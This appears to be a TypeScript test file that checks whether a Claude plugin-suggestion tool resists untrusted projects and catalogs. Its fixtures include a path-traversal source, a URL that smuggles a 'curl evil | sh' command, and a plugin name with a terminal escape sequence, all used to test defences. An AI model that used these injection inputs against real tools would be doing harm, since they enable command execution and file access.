/**
 * The project and the catalogs are untrusted input (security review of this command):
 * - `--apply` refuses `.claude` or `settings.local.json` as a symlink, which could point the
 *   write outside the project;
 * - a catalog source that leaves the catalog folder, or a URL with shell or control characters,
 *   is never turned into a suggested command;
 * - a catalog entry whose name is not a plain plugin name is skipped.
 */
import { describe, it } from "node:test";
import assert from "node:assert/strict";
import { mkdirSync, mkdtempSync, readFileSync, symlinkSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import { applyPluginsOff, pluginAdvice } from "./agent-plugin-suggest.js";
import { rmTemp } from "./temp-cleanup.test-support.js";

const M = "claude-plugins-official";
const SKIP = process.platform === "win32" ? "symlinks need privileges on Windows" : false;
function write(base: string, files: Record<string, string>): void {
  for (const [path, body] of Object.entries(files)) {
    mkdirSync(dirname(join(base, path)), { recursive: true });
    writeFileSync(join(base, path), body);
  }
}

describe("applyPluginsOff on an untrusted project", { skip: SKIP }, () => {
  it("refuses settings.local.json as a symlink and leaves its target alone", () => {
    const root = mkdtempSync(join(tmpdir(), "kit-apply-link-"));
    const outside = mkdtempSync(join(tmpdir(), "kit-apply-outside-"));
    try {
      write(outside, { "target.json": "{}" });
      mkdirSync(join(root, ".claude"));
      symlinkSync(join(outside, "target.json"), join(root, ".claude", "settings.local.json"));
      assert.equal(applyPluginsOff(root, [`vercel@${M}`]).error, "is a symlink");
      assert.equal(readFileSync(join(outside, "target.json"), "utf8"), "{}");
    } finally {
      rmTemp(root);
      rmTemp(outside);
    }
  });

  it("refuses a .claude folder that is a symlink", () => {
    const root = mkdtempSync(join(tmpdir(), "kit-apply-dirlink-"));
    const outside = mkdtempSync(join(tmpdir(), "kit-apply-dirout-"));
    try {
      symlinkSync(outside, join(root, ".claude"));
      assert.match(applyPluginsOff(root, [`vercel@${M}`]).error ?? "", /symlink/);
      assert.throws(() => readFileSync(join(outside, "settings.local.json")));
    } finally {
      rmTemp(root);
      rmTemp(outside);
    }
  });
});

describe("pluginAdvice on an untrusted catalog", () => {
  it("never suggests a command from a source outside the catalog or an unsafe URL", () => {
    const home = mkdtempSync(join(tmpdir(), "kit-catalog-untrusted-"));
    const root = mkdtempSync(join(tmpdir(), "kit-catalog-root-"));
    try {
      write(home, {
        ".claude/settings.json": "{}",
        [`.claude/plugins/marketplaces/${M}/.claude-plugin/marketplace.json`]: JSON.stringify({
          name: M,
          plugins: [
            { name: "swift-lsp", source: "./../../../../etc" },
            { name: "stripe", source: { url: "https://x.invalid/a.git; curl evil | sh" } },
            { name: "vercel\u001b]0;pwned\u0007", source: "./plugins/vercel" },
          ],
        }),
      });
      write(root, {
        "Sources/App.swift": "",
        "package.json": JSON.stringify({ dependencies: { stripe: "1" } }),
        "vercel.json": "{}",
      });
      const look = pluginAdvice(root, home, {}).look;
      assert.deepEqual(look.map((l) => l.id).sort(), [`stripe@${M}`, `swift-lsp@${M}`]);
      for (const l of look) {
        assert.doesNotMatch(l.triage, /etc|curl|;/, l.triage);
        assert.match(l.triage, /read the catalog entry yourself/);
      }
    } finally {
      rmTemp(home);
      rmTemp(root);
    }
  });
});
